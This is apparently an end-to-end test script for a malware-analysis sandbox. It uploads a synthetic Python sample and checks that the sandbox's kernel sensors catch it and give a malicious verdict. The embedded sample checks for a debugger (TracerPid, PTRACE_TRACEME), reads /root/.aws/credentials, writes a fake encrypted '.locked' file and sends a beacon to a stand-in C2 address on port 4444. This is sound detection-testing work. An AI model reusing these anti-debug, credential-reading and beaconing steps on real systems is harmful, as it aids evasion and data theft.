#!/usr/bin/env node
/**
 * Wave 45 Live QEMU + Playwright Verification:
 * Test A (Alpine tracerless):
 *   - Upload w45_tracerless_probe.py via UI with #checkbox-tracerless-mode enabled.
 *   - Sample aborts unless TracerPid == 0 AND ptrace(PTRACE_TRACEME) == 0.
 *   - Spawns child process (kernel_proc_connector), reads /root/.aws/credentials (kernel_fanotify),
 *     creates encrypted canary .locked file, beacons to 198.51.100.88:4444.
 *   - Verifies Honey-Vault breach, kernel telemetry, Raw C2 capture, and MALICIOUS 100/100 verdict.
 *   - Saves wave45_alpine_tracerless_survival.png.
 * Test B (Ubuntu tracerless + Dynamic Per-Boot Identity):
 *   - Boots 2 sequential Ubuntu tracerless sessions, confirms kernel sensors active,
 *     dynamic hostname (/^eng-[0-9a-f]{6}$/), dynamic 32-hex /etc/machine-id != static legacy ID,
 *     and distinct hostnames + machine-ids between boot 1 and boot 2.
 *   - Saves wave45_ubuntu_dynamic_identity.png.
 */

const fs = require('fs');
const path = require('path');
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8045';
const SECRETS_FILE = process.env.MALVIM_SECRETS_FILE || '/tmp/wave45_secrets.env';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

function assert(cond, msg) {
  if (!cond) throw new Error(`ASSERTION FAILED: ${msg}`);
}

async function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

function readAdminKey() {
  assert(fs.existsSync(SECRETS_FILE), `Secrets file missing: ${SECRETS_FILE}`);
  const lines = fs.readFileSync(SECRETS_FILE, 'utf-8').split(/\r?\n/);
  for (const line of lines) {
    if (line.startsWith('MALVIM_ADMIN_API_KEY=')) {
      return line.split('=', 2)[1].trim();
    }
  }
  throw new Error('MALVIM_ADMIN_API_KEY not found in secrets file');
}

async function apiFetch(cookieHeader, urlPath, opts = {}) {
  const headers = { ...(opts.headers || {}), Cookie: cookieHeader };
  return fetch(`${BASE_URL}${urlPath}`, { ...opts, headers });
}

async function waitForAgentReady(cookieHeader, sid, timeoutMs = 60000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const r = await apiFetch(cookieHeader, `/api/v1/sessions/${sid}/events/history`);
    if (r.ok) {
      const data = await r.json();
      const events = Array.isArray(data) ? data : data.events || [];
      const ready = events.find(
        (e) => e.action === 'ready' || (Array.isArray(e.tags) && e.tags.includes('agent:ready'))
      );
      if (ready) return { ready, events };
    }
    await sleep(600);
  }
  throw new Error(`Timed out waiting for agent:ready on ${sid}`);
}

async function execGuest(cookieHeader, sid, command, timeout = 10) {
  const r = await apiFetch(cookieHeader, `/api/v1/sessions/${sid}/exec`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ command, timeout }),
  });
  if (!r.ok) {
    throw new Error(`/exec failed on ${sid}: ${r.status} ${await r.text()}`);
  }
  return r.json();
}

async function main() {
  const adminKey = readAdminKey();

  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-gpu'],
  });

  const consoleErrors = [];
  const pageErrors = [];
  const server5xx = [];
  const cleanupSids = [];

  try {
    const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    const page = await context.newPage();
    page.on('console', (msg) => {
      if (msg.type() === 'error') consoleErrors.push(msg.text());
    });
    page.on('pageerror', (err) => pageErrors.push(err.message));
    page.on('response', (resp) => {
      if (resp.status() >= 500) server5xx.push(`${resp.status()} ${resp.url()}`);
    });

    console.log('[1/5] Authenticating via AuthUnlockModal (MALVIM_AUTH_ENABLED=true)...');
    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'networkidle' });
    const modalVisible = await page.locator('#modal-auth-unlock').isVisible();
    if (!modalVisible) await page.click('#btn-global-auth-status');
    await page.fill('#input-auth-api-key', adminKey);
    await page.fill('#input-auth-user-id', 'wave45_admin');
    await page.click('#btn-auth-unlock-submit');
    await page.waitForFunction(
      () => (document.querySelector('#btn-global-auth-status')?.textContent || '').toLowerCase().includes('admin'),
      { timeout: 10000 }
    );
    // Clear pre-login anonymous mount 401 noise before authenticated checks
    consoleErrors.length = 0;
    pageErrors.length = 0;
    server5xx.length = 0;

    const cookies = await context.cookies();
    const accessCookie = cookies.find((c) => c.name === 'openware_access_token');
    assert(accessCookie && accessCookie.value, 'HttpOnly openware_access_token cookie must be set');
    const cookieHeader = `openware_access_token=${accessCookie.value}`;

    // =========================================================================
    // TEST A: Alpine Tracerless Anti-Debug Survival (TracerPid == 0 & PTRACE_TRACEME)
    // =========================================================================
    console.log('[2/5] Test A: Uploading anti-debug payload in Alpine Tracerless Mode...');
    const samplePath = '/tmp/wave45_tracerless_probe.py';
    const sampleSrc = `#!/usr/bin/env python3
import ctypes, os, socket, subprocess, time

status_txt = open("/proc/self/status", "r", encoding="utf-8", errors="replace").read()
tpid = -1
for line in status_txt.splitlines():
    if line.startswith("TracerPid:"):
        tpid = int(line.split(":", 1)[1].strip())

libc = ctypes.CDLL(None, use_errno=True)
c_pid = os.fork()
if c_pid == 0:
    rc = libc.ptrace(0, 0, 0, 0)  # PTRACE_TRACEME
    os._exit(0 if rc == 0 else 2)
_, st = os.waitpid(c_pid, 0)
ptrace_ok = (os.waitstatus_to_exitcode(st) == 0)
print(f"PROBE_RESULT TracerPid={tpid} ptrace_ok={ptrace_ok}", flush=True)
if tpid != 0 or not ptrace_ok:
    raise SystemExit(1)

# 1. Spawn child command caught by kernel ProcConnectorMonitor
subprocess.run(["/bin/sh", "-c", "sleep 2"], check=False)

# 2. Read Honey-Vault decoy O_RDONLY (caught by kernel FanotifyMonitor!)
with open("/root/.aws/credentials", "r", encoding="utf-8", errors="replace") as f:
    _ = f.read()

# 3. Ransomware canary extension rename/write
with open("/root/Documents/financials.xlsx.locked", "wb") as f:
    f.write(os.urandom(4096))

# 4. Outbound Raw TCP beacon to public C2 IP (transparent NAT -> RawC2SinkServer)
try:
    s = socket.create_connection(("198.51.100.88", 4444), timeout=3.0)
    s.sendall(b"W45_TRACERLESS_BEACON|OK\\n")
    s.close()
except Exception as err:
    print("C2_ERR:", err, flush=True)
time.sleep(0.5)
`;
    fs.writeFileSync(samplePath, sampleSrc, { mode: 0o755 });

    // Open Detonate Sample Modal via WelcomeView #card-launch-file and toggle #checkbox-tracerless-mode
    await page.click('#card-launch-file');
    await page.waitForSelector('#checkbox-tracerless-mode', { timeout: 8000 });
    await page.setInputFiles('input[type="file"]', samplePath);
    await page.check('#checkbox-tracerless-mode');

    const [detResp] = await Promise.all([
      page.waitForResponse((r) => r.url().includes('/api/v1/sessions/detonate') && r.request().method() === 'POST'),
      page.click('#btn-submit-detonation'),
    ]);
    assert(detResp.status() === 201, `Expected 201 from /detonate, got ${detResp.status()}`);
    const detJson = await detResp.json();
    const alpineSid = detJson.session_id;
    cleanupSids.push(alpineSid);
    assert(detJson.trace_mode === 'tracerless', `Expected trace_mode=tracerless, got ${detJson.trace_mode}`);

    await page.waitForFunction((sid) => window.location.href.includes(sid), alpineSid, { timeout: 15000 });
    const { ready: alpineReady } = await waitForAgentReady(cookieHeader, alpineSid, 45000);
    const aSensors = alpineReady?.target?.details?.sensors || {};
    console.log('   Alpine ready sensors:', JSON.stringify(aSensors));
    assert(aSensors.proc_connector === true, 'Alpine ProcConnectorMonitor must be active');
    assert(aSensors.fanotify === true, 'Alpine FanotifyMonitor must be active');

    // Poll until Honey-Vault breach & PROBE_RESULT appear
    let hvBreached = false;
    let probeOutputSeen = false;
    let procConnectorSeen = false;
    let fanotifySeen = false;
    let c2Seen = false;
    let termEvents = [];

    const waitEnd = Date.now() + 25000;
    while (Date.now() < waitEnd) {
      const evR = await apiFetch(cookieHeader, `/api/v1/sessions/${alpineSid}/events/history`);
      const evData = await evR.json();
      termEvents = Array.isArray(evData) ? evData : evData.events || [];

      const hvR = await apiFetch(cookieHeader, `/api/v1/sessions/${alpineSid}/honey_vault`);
      const hvData = await hvR.json();
      hvBreached = Boolean(hvData.breached);

      const sinkR = await apiFetch(cookieHeader, `/api/v1/sessions/${alpineSid}/network`);
      if (sinkR.ok) {
        const sinkData = await sinkR.json();
        const sinks = Array.isArray(sinkData) ? sinkData : sinkData.sinks || [];
        c2Seen = sinks.some((s) => JSON.stringify(s).includes('W45_TRACERLESS_BEACON') || JSON.stringify(s).includes('4444'));
      }

      const termText = termEvents
        .filter((e) => e.category === 'terminal')
        .map((e) => e?.target?.details?.stdout || e?.details?.stdout || '')
        .join('\n');
      probeOutputSeen = termText.includes('PROBE_RESULT TracerPid=0 ptrace_ok=True');
      procConnectorSeen = termEvents.some((e) => e.source === 'kernel_proc_connector');
      fanotifySeen = termEvents.some((e) => e.source === 'kernel_fanotify');

      if (hvBreached && probeOutputSeen && procConnectorSeen && fanotifySeen && c2Seen) break;
      await sleep(750);
    }

    console.log(
      `   Alpine evidence: TracerPid=0&ptrace=${probeOutputSeen}, proc_connector=${procConnectorSeen}, fanotify=${fanotifySeen}, honey_vault=${hvBreached}, c2=${c2Seen}`
    );
    assert(probeOutputSeen, 'Guest payload must observe TracerPid=0 and ptrace(PTRACE_TRACEME)==0');
    assert(procConnectorSeen, 'ProcConnectorMonitor events (source=kernel_proc_connector) expected');
    assert(fanotifySeen, 'FanotifyMonitor events (source=kernel_fanotify) expected');
    assert(hvBreached, 'Honey-Vault breach expected from O_RDONLY /root/.aws/credentials read');
    assert(c2Seen, 'Raw C2 beacon expected from tracerless payload');
    assert(!termEvents.some((e) => e.source === 'strace'), 'Zero strace events expected in tracerless mode');

    // Allow Cockpit UI to paint live events & capture Alpine survival screenshot
    await sleep(1500);
    await page.screenshot({
      path: path.join(ARTIFACTS_DIR, 'wave45_alpine_tracerless_survival.png'),
      fullPage: false,
    });

    // Leave Cockpit view before terminating VM so VncDeck doesn't poll a torn-down session WS
    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });

    // Terminate Alpine session and assert MALICIOUS 100/100 verdict
    const termResp = await apiFetch(cookieHeader, `/api/v1/sessions/${alpineSid}/terminate`, {
      method: 'POST',
    });
    assert(termResp.ok, `Alpine terminate failed: ${termResp.status}`);
    const verdictRes = await apiFetch(cookieHeader, `/api/v1/sessions/${alpineSid}/report`);
    const reportJson = await verdictRes.json();
    const score = reportJson?.verdict?.score ?? reportJson?.score ?? 0;
    const sev = String(
      reportJson?.verdict?.verdict ?? reportJson?.verdict?.severity ?? reportJson?.severity ?? ''
    ).toUpperCase();
    console.log(`   Alpine verdict: ${sev} ${score}/100`);
    assert(sev === 'MALICIOUS' && score === 100, `Expected MALICIOUS 100/100, got ${sev} ${score}`);

    // =========================================================================
    // TEST B: Ubuntu Tracerless + Dynamic Per-Boot Identity
    // =========================================================================
    console.log('[3/5] Test B (Boot 1): Launching Ubuntu 24.04 tracerless session...');
    const ub1Res = await apiFetch(cookieHeader, '/api/v1/sessions', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        os_profile: 'linux_ubuntu',
        trace_mode: 'tracerless',
        ram_mb: 1024,
        smp_cores: 2,
        enable_network: true,
        timeout_sec: 120,
      }),
    });
    if (ub1Res.status !== 201) {
      throw new Error(`Ubuntu boot 1 create failed: ${ub1Res.status} ${await ub1Res.text()}`);
    }
    const ub1 = await ub1Res.json();
    const ub1Sid = ub1.session_id;
    cleanupSids.push(ub1Sid);

    const { ready: ub1Ready } = await waitForAgentReady(cookieHeader, ub1Sid, 75000);
    const ub1Sensors = ub1Ready?.target?.details?.sensors || {};
    console.log('   Ubuntu Boot 1 sensors:', JSON.stringify(ub1Sensors));
    assert(ub1Sensors.proc_connector === true, 'Ubuntu ProcConnectorMonitor must be active');
    assert(ub1Sensors.fanotify === true, 'Ubuntu FanotifyMonitor must be active');

    const id1Exec = await execGuest(
      cookieHeader,
      ub1Sid,
      'printf "HOST=%s MID=%s SM=%s\\n" "$(hostname)" "$(cat /etc/machine-id)" "$(cat /sys/class/dmi/id/product_name 2>/dev/null)"'
    );
    const id1Line = (id1Exec.stdout || '').trim();
    console.log('   Ubuntu Boot 1 identity:', id1Line);
    const m1 = id1Line.match(/HOST=(\S+)\s+MID=([0-9a-f]{32})/);
    assert(m1, `Ubuntu Boot 1 unexpected identity format: ${id1Line}`);
    const [, host1, mid1] = m1;
    assert(/^eng-[0-9a-f]{6}$/.test(host1), `Boot 1 hostname must match eng-<6hex>, got ${host1}`);
    assert(mid1 !== 'c4a79e1b3d204f8a9c61e5b2703f8a14', 'Boot 1 machine-id must NOT be static legacy ID');

    // Navigate Playwright to live Ubuntu Cockpit and capture screenshot
    await page.goto(`${BASE_URL}/sandbox?session=${ub1Sid}`, { waitUntil: 'networkidle' });
    await page.waitForFunction(
      () => document.body.innerText.includes('Ubuntu'),
      { timeout: 10000 }
    );
    // Run a harmless interactive identity check inside Terminal or wait UI hydration
    await sleep(1200);
    await page.screenshot({
      path: path.join(ARTIFACTS_DIR, 'wave45_ubuntu_dynamic_identity.png'),
      fullPage: false,
    });

    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await apiFetch(cookieHeader, `/api/v1/sessions/${ub1Sid}/terminate`, { method: 'POST' });

    console.log('[4/5] Test B (Boot 2): Launching 2nd Ubuntu tracerless session to assert distinct identity...');
    const ub2Res = await apiFetch(cookieHeader, '/api/v1/sessions', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        os_profile: 'linux_ubuntu',
        trace_mode: 'tracerless',
        ram_mb: 1024,
        smp_cores: 2,
        enable_network: true,
        timeout_sec: 120,
      }),
    });
    assert(ub2Res.status === 201, `Ubuntu boot 2 create failed: ${ub2Res.status}`);
    const ub2 = await ub2Res.json();
    const ub2Sid = ub2.session_id;
    cleanupSids.push(ub2Sid);

    const { ready: ub2Ready } = await waitForAgentReady(cookieHeader, ub2Sid, 75000);
    const ub2Sensors = ub2Ready?.target?.details?.sensors || {};
    console.log('   Ubuntu Boot 2 sensors:', JSON.stringify(ub2Sensors));
    assert(ub2Sensors.proc_connector === true && ub2Sensors.fanotify === true, 'Ubuntu Boot 2 kernel sensors must be active');

    const id2Exec = await execGuest(
      cookieHeader,
      ub2Sid,
      'printf "HOST=%s MID=%s SM=%s\\n" "$(hostname)" "$(cat /etc/machine-id)" "$(cat /sys/class/dmi/id/product_name 2>/dev/null)"'
    );
    const id2Line = (id2Exec.stdout || '').trim();
    console.log('   Ubuntu Boot 2 identity:', id2Line);
    const m2 = id2Line.match(/HOST=(\S+)\s+MID=([0-9a-f]{32})/);
    assert(m2, `Ubuntu Boot 2 unexpected identity format: ${id2Line}`);
    const [, host2, mid2] = m2;
    assert(/^eng-[0-9a-f]{6}$/.test(host2), `Boot 2 hostname must match eng-<6hex>, got ${host2}`);
    assert(host2 !== host1, `Boot 1 (${host1}) and Boot 2 (${host2}) must have unique per-boot hostnames`);
    assert(mid2 !== mid1, `Boot 1 (${mid1}) and Boot 2 (${mid2}) must have unique per-boot machine-ids`);

    await apiFetch(cookieHeader, `/api/v1/sessions/${ub2Sid}/terminate`, { method: 'POST' });

    console.log('[5/5] Checking zero console/page/5xx errors...');
    assert(consoleErrors.length === 0, `Console errors: ${consoleErrors.join(' | ')}`);
    assert(pageErrors.length === 0, `Page errors: ${pageErrors.join(' | ')}`);
    assert(server5xx.length === 0, `Server 5xx errors: ${server5xx.join(' | ')}`);

    console.log('ALL WAVE 45 LIVE CHECKS PASSED!');
  } finally {
    await browser.close();
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
